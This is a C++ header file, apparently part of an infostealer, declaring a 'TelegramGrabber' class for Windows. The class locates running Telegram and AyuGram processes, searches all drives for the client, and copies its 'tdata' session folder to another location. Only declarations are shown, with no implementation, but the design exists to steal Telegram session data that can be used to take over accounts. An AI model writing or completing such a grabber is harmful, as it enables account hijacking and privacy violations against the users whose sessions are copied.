#ifndef TELEGRAM_GRABBER_H
#define TELEGRAM_GRABBER_H

#include <string>
#include <vector>
#include <filesystem>
#include <windows.h>
#include <psapi.h>

namespace fs = std::filesystem;

class TelegramGrabber {
public:
    TelegramGrabber();

    bool findTelegramProcesses();
    bool findTelegramOnAllDrives();

    std::string getTelegramPath() const;
    std::string getAyuGramPath() const;

    bool copyTdata(const std::string& destination);

private:
    std::string telegramPath;
    std::string ayugramPath;

    std::string getProcessPath(DWORD processID);
    std::string getProcessPathByName(const char* processName);
    bool findTelegramProcess(const wchar_t* name);
    bool findTelegramProcessInternal(const wchar_t* name, std::string& path);

    bool findTelegramOnAllDrives(const char* clientName, std::string& clientPath);
    bool searchTelegramInDirectory(const fs::path& directory, const char* clientName, std::string& clientPath);
    bool shouldCopyFolder(const std::string& folderName);
    bool copyTdataInternal(const std::string& clientPath, const fs::path& destinationPath);
};

#endif